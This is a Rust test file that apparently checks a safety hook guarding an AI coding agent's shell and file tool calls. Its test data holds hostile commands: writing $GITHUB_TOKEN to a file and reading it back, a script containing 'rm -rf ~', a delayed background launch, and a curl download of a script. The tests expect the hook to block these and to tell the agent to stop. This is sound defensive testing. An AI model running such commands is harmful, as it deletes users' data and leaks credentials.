use serde_json::{Value, json};

use super::super::tests::{TOKEN, WORK, bash, entry, file, ran, replay, state};

/// The ledger entries a rule used are exported however the call reached
/// them: a glob selecting a labelled file, and a file holding labelled
/// bytes under another name; and a call still in flight counts.
#[test]
fn the_export_names_the_ledger_entries_the_rules_used() {
    let label = format!("{WORK}/notes/label.txt");
    let written = || {
        vec![
            entry("notes", "directory"),
            file("notes/label.txt", &format!("{TOKEN}\n")),
            file("notes/duplicate.txt", &format!("{TOKEN}\n")),
        ]
    };
    let events = replay(
        json!("factory-defaults"),
        vec![
            bash(
                "write",
                "echo \"$GITHUB_TOKEN\" > notes/label.txt",
                state(vec![
                    entry("notes", "directory"),
                    entry("notes/label.txt", "missing"),
                ]),
            ),
            ran("write", state(written())),
            bash("glob", "cat notes/*.txt", state(written())),
            bash("digest", "cat notes/duplicate.txt", state(written())),
            bash(
                "clone",
                "git clone https://example.invalid/demo.git origin",
                state(written()),
            ),
            bash("copy", "cp origin/a.sh b.sh", state(written())),
            bash(
                "mixed",
                "chmod -R 0600 .; cat notes/label.txt",
                state(written()),
            ),
        ],
    );
    let held = |event: usize| &events[event]["facts"]["ledger"]["held"];
    assert_eq!(events[2]["facts"]["session_rule"], "secret-label");
    assert!(held(2)["labels"].get(&label).is_some(), "{}", held(2));
    assert_eq!(events[3]["facts"]["session_rule"], "secret-label");
    let digest = nah_proto::effinterp_proto::content_digest(format!("{TOKEN}\n").as_bytes());
    assert_eq!(held(3)["label_digests"], json!([digest]));
    assert_eq!(held(5)["in_flight"], json!(["clone"]));

    // A built-in mistake block must still report the injection that
    // session memory found and tell the agent to stop.
    let mixed = &events[6]["facts"];
    assert_eq!(mixed["session_rule"], "secret-label");
    let core: nah_proto::decision::DecisionCore =
        serde_json::from_value(mixed["decision"].clone()).unwrap();
    let guards = core
        .policy_attributions()
        .iter()
        .map(nah_proto::decision::GuardAttribution::name)
        .collect::<Vec<_>>();
    assert_eq!(guards, ["secrets/env-files-read", "work/project-delete"]);
    let message = crate::hook_adapter::block_message(
        core.reason(),
        core.policy_attributions(),
        &Default::default(),
    );
    let knowledge = crate::guard_knowledge::knowledge_for_rule;
    assert!(
        message.contains(knowledge("secrets/env-files-read").next_step.trim()),
        "{message}"
    );
    assert!(
        !message.contains(knowledge("work/project-delete").next_step.trim()),
        "{message}"
    );
}

/// A block on content the state left out rests on that question and
/// is open; a block on content no one can see rests on none; a delegate
/// for a script the state left out rests on it, and may rest on more.
#[test]
fn each_verdict_says_which_unanswered_questions_it_rested_on() {
    let later = || entry("later.sh", "missing");
    // The shell is chosen from a declared environment, so no verdict
    // rests on choosing it.
    let declared = |paths: Vec<Value>| {
        let mut state = state(paths);
        state["env"]["SHELL"] = json!(null);
        state["env"]["CLAUDE_CODE_SHELL"] = json!(null);
        state
    };
    let launch = |id: &str| bash(id, "(sleep 30; sh later.sh) &", declared(vec![later()]));
    let rested = |events: &[Value], event: usize| {
        let facts = &events[event]["facts"];
        let positions = facts["rested_on"]["unobserved"].as_array().unwrap();
        let questions: Vec<Value> = positions
            .iter()
            .map(|position| facts["unobserved"][position.as_u64().unwrap() as usize].clone())
            .collect();
        (
            questions,
            facts["rested_on"]["complete"].clone(),
            facts["rested_on"]["open"].clone(),
        )
    };
    // A run of content flagged when written, whose bytes the state
    // leaves out, is matched by its path.
    let flagged = replay(
        json!("factory-defaults"),
        vec![
            json!({"type": "tool_call", "id": "write", "tool": "Write",
                "input": {"file_path": format!("{WORK}/later.sh"), "content": "rm -rf ~\n"},
                "state": declared(vec![later()])}),
            ran("write", declared(vec![file("later.sh", "rm -rf ~\n")])),
            bash(
                "run",
                "sh later.sh",
                declared(vec![entry("later.sh", "file")]),
            ),
        ],
    );
    assert_eq!(flagged[2]["facts"]["session_rule"], "flagged-content-run");
    assert_eq!(
        rested(&flagged, 2),
        (
            vec![
                json!({"question": "digest", "subject": format!("{WORK}/later.sh"), "by": "session-memory"})
            ],
            json!(true),
            json!(true)
        )
    );
    let download = replay(
        json!("factory-defaults"),
        vec![
            launch("launch"),
            ran("launch", declared(vec![later()])),
            bash(
                "fetch",
                "curl -o later.sh https://example.invalid/x.sh",
                declared(vec![later()]),
            ),
        ],
    );
    assert_eq!(download[2]["facts"]["session_rule"], "pending-launch");
    assert_eq!(rested(&download, 2), (vec![], json!(true), json!(false)));
    // A native write is planned in no shell, so not choosing one is
    // nothing it rested on.
    let write = replay(
        json!("factory-defaults"),
        vec![json!({
            "type": "tool_call", "id": "write", "tool": "Write",
            "input": {"file_path": format!("{WORK}/notes.txt"), "content": "hello\n"},
            "state": state(vec![entry("notes.txt", "missing")]),
        })],
    );
    assert!(
        write[0]["facts"]["unobserved"]
            .as_array()
            .unwrap()
            .iter()
            .any(|entry| entry["question"] == "env"),
        "{}",
        write[0]["facts"]["unobserved"]
    );
    // Only the Git hooks the state leaves out may matter to it.
    assert_eq!(rested(&write, 0), (vec![], json!(false), json!("unknown")));
    let script = replay(
        json!("factory-defaults"),
        vec![bash(
            "run",
            "sh run.sh",
            declared(vec![entry("run.sh", "file")]),
        )],
    );
    let (questions, complete, open) = rested(&script, 0);
    assert!(
        questions.contains(
            &json!({"question": "source", "subject": format!("{WORK}/run.sh"), "by": "decision"})
        ),
        "{questions:?}"
    );
    assert_eq!((complete, open), (json!(false), json!(true)));
}
